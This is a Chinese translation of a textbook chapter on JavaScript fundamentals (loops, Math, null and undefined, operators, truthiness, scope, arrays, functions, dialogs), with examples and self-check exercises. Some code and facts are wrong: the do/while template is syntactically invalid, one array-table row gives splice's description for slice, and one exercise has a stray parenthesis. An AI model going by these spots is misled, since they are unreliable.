在我们附加到此页面的 JavaScript 代码中，我们将从姓名框获取文本并操作该文本。首先，我们将使用 substring 和 indexOf 方法将其拆分为名和姓。然后，我们将使用 toUpperCase 方法将姓大写，并使用 charAt 方法获取名的首字母。最后，我们将文本作为姓名框的值注回页面。示例 8.26 显示了完整的 JavaScript 代码以及在输入姓名并单击按钮时的页面行为。

```
// Converts a name in first-last order to last, first order.
function convertName() {
var input = document.getElementById("name");
var name = input.value;
var spaceIndex = name.indexOf(" ");
var firstName = name.substring(0, spaceIndex);
var lastName = name.substring(spaceIndex + 1);
lastName = lastName.toUpperCase();
var firstInitial = firstName.charAt(0);
input.value = lastName + ", " + firstInitial + ".";
}
```

### 姓名转换器

请输入您的姓名：

![](img/b9238616310716971170a44e5b96fc70_317_1.png)

### 示例 8.26 姓名转换器 JavaScript 代码

除了通过 charAt 方法访问字符外，你还可以使用 [] 运算符将字符串视为字符数组，其中每个索引对应一个单独的字符。虽然这种访问字符串字符的方法直观且流行，但它不是 ECMAScript 规范的一部分，因此某些浏览器（主要是 Internet Explorer）不支持它。在这些浏览器中，必须使用 charAt 来访问字符串的字符。还要记住，不能使用此表示法来设置字符串的字符，只能用于访问或检查字符。





## 8.2.8 for 循环

for 循环会重复执行一组语句指定的次数。JavaScript 循环的语法与其他编程语言非常相似，包含一个在循环开始时只执行一次的初始化语句、一个指示循环应继续重复多久的逻辑测试，以及在每次循环迭代之间执行的更新。

```
for (initialization; test; update) {
statements;
}
```

### 示例 8.27 for 循环

初始化通常是变量声明和初始化，例如 var i = 0;。测试通常是与刚刚声明的循环变量相关的逻辑表达式，例如 i < 10。（我们将在几个节后详细介绍逻辑表达式：它们与其他语言中使用的逻辑测试几乎相同。）更新是修改循环变量值的语句，例如 i++。

示例 8.28 使用 for 循环计算整数的阶乘。回顾一下，阶乘表示为 n!（其中 n 是非负整数），是所有小于或等于 n 的正整数的乘积。例如，5! = 1 * 2 * 3 * 4 * 5 = 120。计算出的阶乘被放置在 id 为 result 的 span 中。

```
<h1>Factorializer</h1>
<p>Type an integer:</p>
<div>
<input id="number" type="text" size="4" />
<button onclick="factorial();">Compute</button>
<span id="result"></span>
</div>
```

```
function factorial() {
var input = document.getElementById("number");
var number = input.value;
var result = 1;
for (var i = 1; i <= number; i++) {
result = result * i;
}
var span = document.getElementById("result");
span.innerHTML = result;
}
```

### 阶乘计算器

输入一个整数：

![](img/b9238616310716971170a44e5b96fc70_318_0.png)

### 示例 8.28 for 循环

我们经常犯的一个错误是在 for 循环的头部不小心写成 int 而不是 var。在 C 和 Java 中写了这么多这样的 for 循环，这很容易成为一个错误。如果你这样做，你会在循环头部看到关于缺少分号的语法错误；基本上 JavaScript 不理解关键字 int。图 8.12 显示了此类错误的 Firebug 输出。

![](img/b9238616310716971170a44e5b96fc70_319_0.png)

### 图 8.12 使用 int 而不是 var 的 for 循环

JavaScript 和 Java 中 for 循环的另一个微妙区别是，循环结束后计数器变量 i 仍然存在。我们将在后面的章节中详细讨论变量作用域。

## 8.2.9 Math 对象

Math 对象是一个预定义的全局 JavaScript 对象，包含数学常数和函数的属性和函数。你访问 Math 对象中包含的属性和函数，就像在 Java 中访问静态成员和方法一样。表 8.13 和表 8.14 列出了 Math 对象中最常用的常数和函数。Math 还有几个未列出的属性和函数，例如 LOG10E 和 atan。

```
Math.property
Math.method(parameters)
```

### 示例 8.29 Math 属性和方法的语法模板

| 常数 | 描述 |
|---|---|
| Math.E | 欧拉数，自然对数的底 |
| Math.LN2 | 2 的自然对数，约为 0.693 |
| Math.PI | 圆周长与直径的比值，约为 3.14159 |

### 表 8.13 Math 常数

示例 8.30 展示了使用各种 Math 方法的示例。

```
var r = 5;
var circleArea = Math.PI * Math.pow(r, 2);
var randNum = Math.random() * 10;
var smaller = Math.min(circleArea, randNum);
```

### 示例 8.30 使用 Math 对象

如果要生成随机数，请使用 Math.random 函数，它返回 0 到 1 之间的随机实数。如果要获取不同范围的随机数，请对 Math.random 的结果进行乘和/或加运算。如果要获取整数而不是实数，请在将 Math.random 的结果缩放到所需范围后，对其调用 Math.floor 或 parseInt。例如，要生成 1 到 10 之间的随机整数，请使用以下代码：

```
var rand = parseInt(Math.random() * 10) + 1; // integer from 1-10
```

| 函数 | 描述 |
| :--- | :--- |
| Math.abs(x) | 返回数字 x 的绝对值 |
| Math.ceil(x) | 返回大于或等于数字 x 的最小整数 |
| Math.cos(x) | 返回弧度 x 的余弦值 |
| Math.floor(x) | 返回小于或等于数字 x 的最大整数 |
| Math.log(x) | 返回以 e 为底的 x 的对数 |
| Math.max(x, y) | 返回 x 和 y 中较大的值 |
| Math.min(x, y) | 返回 x 和 y 中较小的值 |
| Math.pow(base, exponent) | 返回 base 的 exponent 次幂 |
| Math.random() | 返回 0（包含）到 1（不包含）之间的伪随机数 |
| Math.round(x) | 返回数字 x 四舍五入到最接近的整数的值 |
| Math.sin(x) | 返回弧度 x 的正弦值 |
| Math.sqrt(x) | 返回数字 x 的平方根 |
| Math.tan(x) | 返回弧度 x 的正切值 |

### 表 8.14 Math 函数

## 8.2.10 null 和 undefined 值

JavaScript 有两个特殊的“空”值，它们在微妙之处有所不同。null 值表示缺少值，这与其他编程语言中的情况类似。undefined 值实际上根本不是一个值；它表示未指定、未声明或未定义的东西。尚未声明的变量的值是 undefined，而不是 null。undefined 也是不返回值的函数所返回的内容。

学生们常常对这两个值的区别感到困惑；它们似乎都表示缺少值。有时我们将 null 描述为“不”值，将 undefined 描述为“咦？”值。返回 null 的函数试图说：“不，我没有任何结果可给你。”undefined 值是 JavaScript 说“咦？我不明白你的意思”的方式。换句话说，如果变量持有 null 值，则变量确实存在，但尚未拥有任何有意义或可用的值；但如果变量具有 undefined 值，则意味着该变量根本未被声明，本质上不存在。

在编写 JavaScript 程序时，你可能会在各种地方遇到这两个值中的每一个。例如，如前所述，当你传递页面上找不到的 id 时，函数 document.getElementById 会返回 null。如果你的程序有 bug 并尝试访问未声明的变量或其他标识符，则更有可能遇到 undefined。

null 和 undefined 值会让新手学生感到困惑。你可能在代码出错时看到它们。例如，如果你尝试弹出尚未声明的变量的值，消息框通常会显示单词 undefined 而不是其他内容。

### 常见错误

程序显示“undefined”

![](img/b9238616310716971170a44e5b96fc70_320_0.png)

考虑之前的名称转换器示例。如果我们不小心在代码的最后一行将变量 lastName 错误地大小写为 lastname，会发生什么？由于 lastname 不是已声明的变量，其值为 undefined。当 undefined 值与代码中的字符串（如 ", "）连接时，它会转换为字符串 "undefined"，从而导致示例 8.31 中显示的奇怪输出。

```
function convertName() {
	var input = document.getElementById("name");
	var name = input.value;
	var spaceIndex = name.indexOf(" ");
	var firstName = name.substring(0, spaceIndex);
	var lastName = name.substring(spaceIndex + 1);
	lastName = lastName.toUpperCase();
	var firstInitial = firstName.charAt(0);
	input.value = lastname + ", " + firstInitial + ".";
}
```

### 名称转换器

输入你的姓名：

![](img/b9238616310716971170a44e5b96fc70_321_0.png)

### 示例 8.31 常见错误：undefined 结果

幸运的是，Firebug 仍然会向我们显示一条错误消息，指出变量 lastname 是 undefined，如图 8.13 所示，这有助于我们追踪错误。Firebug 真是救命稻草！

![](img/b9238616310716971170a44e5b96fc70_321_1.png)

### 图 8.13 Firebug 显示错误消息





## 自我检查

- 6. JavaScript 中哪种类型等同于 Java 的 int（整数）？double（实数）呢？
- 7. 写一行代码，声明一个名为 gpa、值为 2.7 的数值变量。
- 8. 如果在未先声明变量的情况下给变量赋值，会发生什么？
- 9. 当你的程序无法运行且没有任何输出时，可以做哪三件事？

- 10. 不使用计算机，计算以下每个数值表达式的结果：
  - 12 - 2 - 3
  - 12 - (2 - 3)
  - 22 + 4 * 2
  - 3 * 4 + 2 * 3
  - 4 * 3 / 8 + 2.5 * 2
  - 26 % 10 % 4 * 3
  - "2 + 2 " + 3 + 4
  - 3 + 4 + " + 2 + 2"
  - 10.0 / 2 / 4
  - 23 % 8 % 3
  - 17 % 8 / 4
  - (2.5 + 3.5) / 2
  - 9/4 * 2.8 - 5/4
  - "$" + 9.0 / 4.0 + 1

- 11. 计算以下每个 Math 表达式的结果：
  - Math.abs(-1.6)
  - Math.abs(2 + -4)
  - Math.pow(6, 2)
  - Math.ceil(9.2)
  - Math.max(4, 7)
  - Math.min(-2, -5)
  - Math.sqrt(64)
  - 100 + Math.floor(41.1 + 1.7)
  - Math.sqrt(16) * Math.max(Math.abs(5), Math.abs(3))
  - 7 - 2 + Math.log(Math.pow(Math.E, 5))

给定以下变量声明：

```
var str1 = "Q.E.D.";
var str2 = "Arcturan Megadonkey";
var str3 = "Sirius Cybernetics Corporation";
```

计算以下每个字符串表达式的结果：

- str1.length
- str1.toLowerCase()
- str2.substring(10, 14)
- str1.indexOf(".")
- str2.indexOf("donkey")
- str3.indexOf("X")
- str2 + str3.charAt(17)
- str3.substring(7, 12)
- str3.substring(9, str3.indexOf("e"))
- str2.toLowerCase().substring(9, 13)

- 13. 为什么 JavaScript 既有 null 值又有 undefined 值？它们有什么区别？

## 8.3 程序逻辑

在本节中，我们将讨论布尔逻辑以及如何使用 if/else 条件语句。最后，我们将讨论用于无限重复的 while 循环。条件语句也可以使用 JavaScript 的 switch 语句编写，但本书不涉及。

### 8.3.1 比较运算符

比较运算符（也称为关系运算符）检查一对操作数并产生布尔结果。如果两个操作数不是同一类型，JavaScript 会自动尝试将它们转换为相同类型。表 8.15 总结了常见的比较运算符。

| 运算符 | 描述 |
|---|---|
| > | 大于 |
| >= | 大于或等于 |
| < | 小于 |
| <= | 小于或等于 |
| == | 相等（测试值是否匹配，忽略类型） |
| === | 严格相等（测试值和类型是否都匹配） |
| != | 不相等（测试值是否不同，忽略类型） |
| !== | 严格不相等（测试值或类型是否不匹配） |

表 8.15 比较运算符

如果你读过关于 PHP 的章节，所有这些运算符都很熟悉。如果没有，=== 和 !== 运算符可能是唯一不熟悉的。由于 JavaScript 尝试自动将两个不同类型的操作数转换为可比较的两个操作数，因此存在你希望实际同时测试值和类型的情况。=== 和 !== 会同时测试值和类型，而 == 和 != 运算符只测试值。表 8.16 演示了几种测试。

| 表达式 | 结果 |
|---|---|
| 5 < 10.0 | true |
| 7 == "7" | true |
| 7 === "7" | false |
| 7 != "7.0" | false |
| 7 !== "7.0" | true |
| 42 < "hello" | false |
| 42 >= "hello" | false |
| 10 > "3 french hens" | false |

表 8.16 逻辑测试

虽然 JavaScript 在混合类型时会尽力做正确的事情，但有时测试中包含的值根本无法比较。在这种情况下，测试结果始终为 false。例如，字符串 "hello" 没有数值，因此测试 "hello" < 42 将为 false。

许多程序员建议始终使用 === 和 !== 运算符，而不是 == 和 !=，因为后者这些宽松运算符会出现一些不寻常的情况。宽松运算符有不寻常的转换和相等规则，并不总是直观。例如：

- `"" == "0"` 是 false
- `0 == ""` 是 true
- `null == undefined` 是 true
- `"\t" == 0` 是 true

上述所有测试在使用 === 时都会产生 false。JavaScript 大师 Douglas Crockford 在他的书《JavaScript: The Good Parts》中将 == 和 != 称为 === 和 !== 的“邪恶双胞胎”。

关系运算符的优先级与许多其他语言相同。关系运算符（<、<=、>、>=）的优先级低于加法和减法，而相等运算符（==, !=, ===, !==）的优先级就低于此。本节末尾给出了详细说明 JavaScript 运算符优先级的完整表格。可以使用括号强制任何所需的求值顺序。

### 8.3.2 条件语句：if/else

JavaScript 的 if 和 if/else 语句的语法与其他语言几乎完全相同。

```
if (test) {
statements;
}
```

```
if (test) {
statements;
} else if (test) {
statements;
} else {
statements;
}
```

### 示例 8.32 if 和 if/else 语句的语法模板

示例 8.33 使用 if/else 语句将字符串中每隔一个字母大写。这是通过遍历每个字符完成的。如果其索引是偶数，我们将其大写，否则将其小写。名为 newName 的字符串在循环结束时会增长到包含完整的重新大写的名称。

```
<h1>Name Capitalizer</h1>
<p>Type your name:</p>
<div>
<input id="name" type="text" size="24" />
<button onclick="capitalize();">Capitalize it!</button>
</div>

// Capitalizes every other letter of a given name.
function capitalize() {
var input = document.getElementById("name");
var name = input.value;
var newName = "";
for (var i = 0; i < name.length; i++) {
if (i % 2 == 0) {
newName += name.charAt(i).toUpperCase();
} else {
newName += name.charAt(i).toLowerCase();
}
}
input.value = newName;
}
```

### 示例 8.33 if/else 语句

### 8.3.3 布尔值

**真值**
在逻辑表达式中被解释为 true。

**假值**
在逻辑表达式中被解释为 false。

JavaScript 与 C 或 Java 之间的另一个区别在于 JavaScript 将任何原始值评估为布尔值的方式。JavaScript 中只有两个布尔字面量，true 和 false，但任何其他原始值（即 Number、String、null 和 undefined 类型的值）也可以作为布尔值进行评估。被视为 false 但不是 false 字面量的值称为假值。同样，评估为 true 但不是 true 字面量的值称为真值。

- 以下值被视为假值：
  - 0
  - NaN
  - "", 空字符串
  - null
  - undefined

所有其他值都被视为真值。表 8.17 显示了真值和假值的示例。在示例 8.34 中，第一个 alert 会显示，因为字符串是真值。（贴切地说，“Stephen Colbert”在 JavaScript 中具有 truthiness）。第二个不会显示，因为 0 和 null 都是假值。表 8.17 列出了一些其他值以及它们是真值还是假值。

```
var msg = "Stephen Colbert";
if (msg) {
  alert("And that's The Word."); // this message will show
}
var x = 0;
var y = null;
if (x || y) {
  alert("This message is not going to show.");
}
```

### 示例 8.34 使用真值和假值

| 真值 | 假值 |
|---|---|
| 314, 811, -52, 2.14 | 0, 0.0, 0, -000, NaN |
| "Hello!", 'Hasta Luego.' | "", '' |
| "0", "0.0", "null", "undefined" | null, undefined |

表 8.17 真值和假值

在使用变量之前检查变量是否有值通常很重要。许多新 JavaScript 程序员忘记这样做。除此之外，他们还忘记必须检查变量是否为 undefined。如果你将编写他人将使用的函数，检查 null 和 undefined 值尤其重要。你不希望他人的错误值破坏你的代码。示例 8.35 测试变量是否已定义且有值，但其样式不佳。

![](img/b9238616310716971170a44e5b96fc70_326_0.png)

```
if (myVariable != null && myVariable != undefined) {
  ...
}
```

### 示例 8.35 测试 null/undefined 值的新手方式

由于 null 和 undefined 都是假值，我们可以使用示例 8.36 中所示的更简洁的 if 语句更轻松地检查变量是否有值。

```
if (myVariable) {
  ...
}
```

### 示例 8.36 测试 null/undefined 值的绝地方式

### 8.3.4 逻辑运算符

就像在 Java、C 和 C++ 中一样，你可以使用逻辑运算符 &&（AND）、||（OR）和 !（NOT）形成更复杂的布尔表达式。表 8.18 列出了这些运算符。





| 运算符 | 含义 | 描述 |
|---|---|---|
| value1 && value2 | 与（AND） | 当两个值均为 "truthy" 时为 true |
| value1 \|\| value2 | 或（OR） | 当任一值（或两个值）为 "truthy" 时为 true |
| !value | 非（NOT，取反） | 当值为 "falsey" 时为 true |

### 表 8.18 逻辑运算符

当这些运算符的操作数为布尔值时，它们的工作方式与 Java 和 C 中相同。JavaScript 对 && 和 \|\| 运算符执行短路求值，如同其他语言中所见。换句话说，如果 && 的左操作数求值为 false，或 \|\| 的左操作数求值为 true，则整个测试的结果已经确定，因此不会对右操作数求值。

与其他编程语言不同，JavaScript 的 && 和 \|\| 在操作数为非布尔值时可以产生非布尔结果。当 && 与非布尔值一起使用时，如果左操作数可以转换为 false，则返回左操作数，否则返回右操作数。

```javascript
var a = 15 && 30;      // a is 30
var b = "Tea" && "Coffee"; // b is "Coffee"
var c = null && "Coffee";    // c is null
var d = "Coffee" && "";      // d is ""
```

### 示例 8.37 && 运算符

当 \|\| 与非布尔值一起使用时，如果左操作数可以转换为 true，则返回左操作数，否则返回右操作数的值。由于这种行为，\|\| 运算符也被称为“默认运算符”。我们可以在以下情况使用 \|\|：只有当变量的值有效（非 null、undefined 或其他 falsey 值）时才为其赋值，否则赋予默认值。示例 8.38 展示了 \|\| 的一些示例。

```javascript
var s = "Espresso";
var n = null;
var e = s || "Coffee"; // e is "Espresso"
var f = n || "Coffee"; // f is "Coffee"
var g = n || s;        // g is "Espresso"
var h = 0 || n;        // h is null
```

### 示例 8.38 \|\| 运算符

使用此“默认运算符”概念的一个巧妙方法是在失败时提供默认值。例如，示例 8.39 中的代码会导致程序在用户向捐赠金额文本框输入空值或无效值时，使用 5.00 美元的捐赠金额。

```javascript
var textField = document.getElementById("donationamount");
var donation = textField.value || 5.00;
```

### 示例 8.39 使用 \|\| 运算符提供默认值

! 运算符始终产生布尔值。如果其单个操作数为 truthy，则求值为 false；否则求值为 true。

逻辑运算符的优先级非常低，但高于赋值运算符。此外，&& 的优先级高于 \|\|。既然我们已经讨论了许多基本 JavaScript 运算符，可以列出所有常用运算符的完整优先级表。表 8.19 按降序列出了它们。

| 类别 | 运算符 |
|---|---|
| 成员 | . [ ] |
| 调用/创建实例 | () new |
| 取反和自增/自减 | ! - ++ -- |
| 乘除 | * / % |
| 加减 | + - |
| 关系 | < <= > >= |
| 相等 | == != === !== |
| 逻辑与 | && |
| 逻辑或 | \|\| |
| 赋值 | = += -= *= /= %= |

### 表 8.19 运算符优先级（降序）

## 8.3.5 while 循环

while 循环是另一种用于实现重复的语句，类似于 for 循环。与 for 循环不同，while 循环最常用于所谓的不定重复，即重复次数事先未知。JavaScript 中 while 循环的语法和行为与 Java、C 或 C++ 中的相同，如示例 8.40 所示。

```javascript
while (test) {
 statements;
 }
```

### 示例 8.40 while 循环语法模板

例如，示例 8.41 使用 while 循环查找用户输入的年份之后的下一个 10 个闰年。回顾一下，闰年是能被 4 整除的年份，但整百年份必须能被 400 整除（例如 1900 和 2100 不是闰年）。使用 while 循环解决此问题很合适，因为我们必须检查用户输入年份之后的每一年，并且不知道在找到第 10 个闰年之前需要测试多少年。

```html
<h1>Leap Years</h1>
<p>Type a year:</p>
<div>
<input id="year" type="text" size="24" />
<button onclick="leapYears();">Compute Leap Years</button> <br />
<span id="output"></span>
</div>
```

```javascript
// Displays the next 10 leap years after a given year.
function leapYears() {
 var input = document.getElementById("year");
 var year = parseInt(input.value);
 var output = document.getElementById("output");
 output.innerHTML = "Next 10 leap years after " + year + ": ";
 var count = 0;
 while (count < 10) {
 if (year % 400 == 0 || (year % 100 != 0 && year % 4 == 0)) {
 count++;
 output.innerHTML += " " + year;
 }
 year++;
 }
}
```

### 闰年

输入年份。

![](img/b9238616310716971170a44e5b96fc70_329_0.png)

### 示例 8.41 while 循环

JavaScript 还具有 do/while 循环，使用与 C 和 Java 相同的语法和行为。do/while 循环在每次循环结束时进行测试，而不是在开始时，因此保证至少执行一次循环体。语法如示例 8.42 所示，但我们不会详细介绍 do/while。

```javascript
do {
 statements;
 while (test);
}
```

### 示例 8.42 do/while 循环语法模板

### 自测

- 14. 为什么 JavaScript 同时有 == 和 === 运算符？它们有什么区别？

- 15. 下列每个表达式是“truthy”还是“falsey”？
  - 0.000
  - "no"
  - null
  - ""
  - "false"
  - parseInt(0.97)
  - 42 / "ten"

- 16. 下列每个表达式中，每个变量存储什么值？
  - var a = 2 || 3;
  - var b = 0 || 42;
  - var c = 0 && 42;
  - var d = "you" && "me";
  - var e = "ok" && null;
  - var f = "" && "0" || "1";
  - var g = null || 1 || null || 2;

- 17. 编写以下代码的更好版本，使用更简洁的 if 测试：

```javascript
if (amount == null || amount == undefined) {
 var warning = document.getElementById("warningarea");
 warning.innerHTML = "You did not type an amount! Try again.");
}
```

## 8.4 高级 JavaScript 语法

在本节中，我们将介绍 JavaScript 的一些更高级语法，例如变量作用域的细微差别、用于存储数据列表的数组、使用参数和返回值的函数，以及用于用户输入的对话框。

## 8.4.1 作用域和全局变量

- **局部变量**：仅在特定函数内存在的变量。
- **全局变量**：页面上任何 JavaScript 代码都可以看到和修改的变量。

在 JavaScript 中，有两种变量作用域：局部和全局。局部变量是在函数内使用 var 关键字声明的变量。局部变量仅在声明它的函数内可用。全局变量是在函数外声明的变量，或隐式声明的变量。即使在函数内隐式声明的变量也被视为全局变量。全局变量通常在 JavaScript 文件顶部声明，以便易于查找和注意。由于隐式声明的变量始终是全局的，我们强烈建议您始终使用 var 声明变量。使用 var 声明变量（尤其是函数内的变量），可以防止令人困惑的错误：程序员意图在两个独立的函数中拥有同名的两个局部变量，但由于使用了隐式声明，结果却得到一个常用名的全局变量。示例 8.43 展示了全局变量和局部变量的混合以及各自的行为。

```javascript
var a = 2;              // global variable

// out here, a = 2, b = undefined, c = undefined

function scopeTest() {
  a = 2 * 2;
  b = 3;              // implicitly declared (global) by assignment
  var c = 8;          // local variable
} // in here, a = 4, b = 3, c = 8

scopeTest();

// out here, a = 4, b = 3, c = undefined
```

### 示例 8.43 全局变量和局部变量

应当注意的是，在大多数语言中，全局变量被视为不良风格，在 JavaScript 中我们尽量减少其使用。有时，全局变量是存储我们希望在任何特定函数之外存在的长期数据的最佳方式，但包含大量全局变量的程序通常显示出对在函数之间正确共享数据的方式（例如参数和返回值，我们将在本节后面讨论）缺乏理解。

## 8.4.2 数组

JavaScript 提供 Array 类型；数组存储一个索引值列表。创建数组的语法如示例 8.44 所示。





var name = [];
var name = [value, value, ..., value];

### 示例 8.44 构建数组的语法模板

JavaScript 数组索引从 0 开始，可以使用 [] 运算符访问数组中的元素。数组有一个 length 属性，用于存储其元素个数，或者更准确地说，比数组中存储的最高索引大 1。示例 8.45 展示了如何为数组元素赋值、访问元素，以及使用 length 属性和 for 循环遍历其元素。

```
var xgames = [];
xgames[0] = "Freestyle BMX";
xgames[1] = "MotoX";
xgames[2] = "Skateboarding";
xgames[3] = "Surfing";
xgames[4] = "Rallying";
// xgames.length is 5 now
for (var i = 0; i < xgames.length; i++) {
// alert all games stored in the array
alert(xgames[i]);
}
```

### 示例 8.45 使用数组

## 数组方法

除了 length 属性之外，Array 对象还提供了一些方法，如表 8.20 所示。几个方法带有可选参数，因此按需展示了多种调用方式。

| 方法 | 描述 |
| :--- | :--- |
| concat(array1, ..., arrayN) | 连接两个或多个数组并返回一个新数组 |
| indexOf(value) | value 第一次出现的索引（未找到时为 -1） |
| join(), join(separator) | 返回由可选分隔符分隔的连接数组元素的字符串（默认逗号） |
| lastIndexOf(value) | value 最后一次出现的索引（未找到时为 -1） |
| pop() | 从数组中删除最后一个元素并返回它 |
| push(value1, ..., valueN) | 向数组末尾添加一个或多个元素 |
| reverse() | 就地反转数组元素的顺序 |
| shift() | 删除并返回数组中的第一个元素 |
| slice(startIndex) | 返回现有数组的子数组，从 startIndex（包含）到 endIndex（不包含）。如果省略 endIndex，则一直到数组末尾 |
| slice(startIndex, endIndex) | 从给定索引开始删除数组中的 count 个元素，并在此处插入给定的新元素 |
| splice(index, count, value1, ..., valueN) | 从给定索引开始删除数组中的 count 个元素，并在此处插入给定的新元素 |
| sort() | 就地排序数组元素 |
| toString() | 将数组转换为字符串，例如 "1,2,3" |
| unshift(value1, ..., valueN) | 向数组前面添加一个或多个元素 |
| every, filter, forEach, map, reduce, some | 高级迭代，函数式编程 |

表 8.20 数组方法

slice 和 splice 方法特别有用。slice 方法基于现有数组元素的一个子范围返回一个较小的数组。例如：

```
// index 0 1 2 3 4 5
var a1 = ["Leo", "Mike", "Don", "Raph", "Splinter", "April"];
var a2 = a1.slice(2, 5); // ["Don", "Raph", "Splinter"]
var a3 = a1.slice(0, 1); // ["Leo"]
```

splice 方法是添加和删除数组内容的瑞士军刀。不应将其与 slice 混淆。通过传递起始索引和计数，可以用它从数组中删除从该索引开始的那么多元素，并将元素向左移动以填补空缺：

```
// index 0 1 2 3 4 5
var a1 = ["Leo", "Mike", "Don", "Raph", "Splinter", "April"];
a1.splice(2, 3); // a1 is now ["Leo", "Mike", "April"]
```

splice 不返回新数组，而是修改现有数组。splice 方法可以通过在起始索引和计数之后提供值来向数组中插入新元素。要在不删除现有元素的情况下插入新元素，请使用计数为 0。要替换，请使用大于 0 的计数。

```
// index  0   1   2   3   4   5
var a1 = ["Leo", "Mike", "Don", "Raph", "Splinter", "April"];
// replace 4 elements at index 1 with "Bebop", "Krang"
a1.splice(1, 4, "Bebop", "Krang"); // ["Leo", "Bebop", "Krang", "April"]
// insert new element "Don" at index 2
a1.splice(2, 0, "Don"); // ["Leo", "Bebop", "Don", "Krang", "April"]
```

## 示例程序：喜欢的乐队

假设我们想编写一个程序来显示用户最喜欢的摇滚乐队列表。我们的网页将有一个方法将乐队添加到列表末尾，一个方法用于反转列表顺序，还有一个方法用于清空列表。每当列表发生变化时，id 为 list 的 span 将被更新以显示当前的最喜欢乐队列表。示例 8.46 显示了相关的 HTML 代码。

```
<h1>Rock Bands</h1>
<p>Type a band's name:</p>
<div>
<input id="band" type="text" size="24" /> <br />
<button onclick="addToList();">Add</button>
<button onclick="reverseList();">Reverse</button>
<button onclick="clearList();">Clear</button> <br />
<span id="list"></span>
</div>
```

![](img/b9238616310716971170a44e5b96fc70_334_0.png)

### 示例 8.46 摇滚乐队 HTML 代码

现在让我们看看相关的 JavaScript 代码。数组是存储最喜欢乐队列表的理想结构。但我们不应该在任何特定方法内部声明它，因为它只会存在到该方法结束。为了使其在页面整个生命周期内存活，我们可以在代码顶部将乐队列表声明为全局变量。所有函数都可以引用这个全局变量。

```
var bandList = []; // global list of favorite bands
```

每个操作（添加、反转、清空）都会以某种方式修改数组的内容。我们需要获取列表的内容，将其格式化为字符串，并将该字符串放入 id 为 list 的 span 中。由于我们不想在每个方法中重复此代码，让我们创建一个名为 updateList 的辅助方法来执行此操作。事件处理方法可以调用 updateList 方法，该方法通过使用数组的 join 方法将数组转换为字符串。

```
function updateList() {
var output = document.getElementById("list");
output.innerHTML = "[" + bandList.join(", ") + "]";
}
```

向列表添加值的代码将从 id 为 band 的输入框获取值，并使用 push 方法将其添加到数组末尾。反转列表的代码将调用数组的 reverse 方法；清空列表的代码将列表设置为空数组 []。在每个操作之后，我们将调用 updateList 以确保屏幕更新以显示数组的当前内容。如果没有此调用，屏幕上的列表将不会有任何变化。示例 8.47 显示了完整代码以及添加多个项目后列表的屏幕截图。

```
var bandList = []; // global list of favorite bands

function addToList() {
var input = document.getElementById("band");
bandList.push(input.value);
input.value = ""; // clear the text box
updateList();
}
```

```
function clearList() {
bandList = [];
updateList();
}
```

```
function reverseList() {
bandList.reverse();
updateList();
}
```

```
function updateList() {
var output = document.getElementById("list");
output.innerHTML = "[" + bandList.join(", ") + "]";
}
```

![](img/b9238616310716971170a44e5b96fc70_335_0.png)

### 示例 8.47 摇滚乐队 JavaScript 代码和输出

## 8.4.3 函数参数和返回值

**参数**
由调用者传递给函数并影响函数执行的值。

与 C、C++ 和 Java 中的函数和方法一样，JavaScript 函数是一组具有名称的语句，可以在程序的其他位置调用（执行）。我们已经在所有 JavaScript 示例中使用函数来处理事件。如我们在上一个乐队示例中所见，函数可以调用其他函数。

JavaScript 函数可以接受称为参数的输入值来指导其行为。参数允许方法的调用者向该方法传递信息。参数对于编写可以处理一系列类似任务的通用方法很有用。到目前为止，我们编写的函数都没有接受任何参数，但示例 8.48 显示了声明带有参数的函数的模板。示例 8.49 显示了一个接受两个参数并使用它们在页面元素上显示名称的函数。

```
function name(parameter1, parameter2, ..., parameterN) {
  statements;
}
```

### 示例 8.48 带参数的函数语法模板

```
// Accepts a first and last name as parameters and displays them on
// the page in "LAST NAME, First Initial." format.
function convertName(firstName, lastName) {
  lastName = lastName.toUpperCase();
  var firstInitial = firstName.charAt(0);

  var input = document.getElementById("name");
  input.value = lastName + ", " + firstInitial + ".";
}
```

### 示例 8.49 带参数的函数

声明参数只需要其名称；不需要写入类型，也不使用 var 关键字。虽然未指定类型，但程序员通常会对传递的值类型做出假设。convertName 函数中的代码只有在传递字符串值时才能正常工作；任何其他类型的值都可能会产生关于缺少 toUpperCase 方法或类似问题的错误。

如果向函数传递了错误数量的参数，解释器不会像你可能期望的 C、C++ 或 Java 那样给出编译器错误或警告。如果传递了太多参数，则忽略额外的参数。如果传递的参数太少，则其余参数的值为 undefined。这可以用于实现带有可选参数的函数。

函数还可以返回一个值，将该值发送回其调用者。函数可以接受任意数量的参数，但最多只能返回一个值。值使用 return 语句返回，如示例 8.50 所示。请注意，声明函数时不会显式写入返回类型。如果要返回某个内容，只需直接返回它，JavaScript 会自行处理。

```
function name(parameter1, parameter2, ..., parameterN) {
  statements;
  return value;
}
```

### 示例 8.50 带返回值的函数语法模板

示例 8.51 显示了一个接受两个参数并返回值的函数。示例 8.52 显示了对该函数的调用。

```
function rightTriangleArea(base, height) {
  return 0.5 * base * height;
}
```

### 示例 8.51 带返回值的函数

```
var tArea = rightTriangleArea(5, 3);
```

### 示例 8.52 带返回值的函数调用





return 语句停止函数的执行。如果其后跟一个值，则该值返回给调用者。如果 return 语句后未指定值，或者函数没有 return 语句，则函数退出，返回的值为 undefined。

## 8.4.4 输入对话框

我们可以使用已经见过的表单控件来实现精美的用户界面。但有时你希望弹出一个对话框来询问用户信息或通知重要事件。在这些情况下，你可能希望使用 JavaScript 内置的对话框函数。我们已经见过 alert 函数，它会弹出一个消息对话框。

为了在上述示例中获取用户输入，我们必须使用第二种弹出框：提示框。prompt 函数接受两个参数：一个字符串消息和一个默认初始值。第二个参数是可选的；事实上，我们经常省略它，以便框的初始文本为空。与警告框不同，提示框有两个按钮：OK 和 Cancel。如果用户按 OK 或按 Enter，prompt 函数返回对话框文本框中的字符串。（如果未输入文本，则返回空字符串。）如果按 Cancel 或用户按 Escape 键，则无论文本框中的文本如何，prompt 函数都返回 null。

| 函数 | prompt("message") prompt("message", "default value") |
| 描述 | 在弹出框中提示用户输入一个值 |
| 返回 | 用户输入的字符串，如果用户取消则为 null |

```
var year = prompt("Please enter your birth year.");
```

![](img/b9238616310716971170a44e5b96fc70_337_0.png)

### 示例 8.53 提示框

Web 程序员通常希望做的一件事是确认用户操作，例如确认用户确实打算提交刚刚输入的信息。这可以使用第三种输入对话框来完成：确认框。confirm 函数用于与用户验证某事。该框有两个按钮：OK 和 Cancel。如果用户按 OK，confirm 返回 true。如果用户按 Cancel，函数返回 false。

| 函数 | confirm("message") |
| 描述 | 确认用户的决定 |
| 返回 | 如果用户单击 OK 则为 true，如果用户单击 Cancel 则为 false |

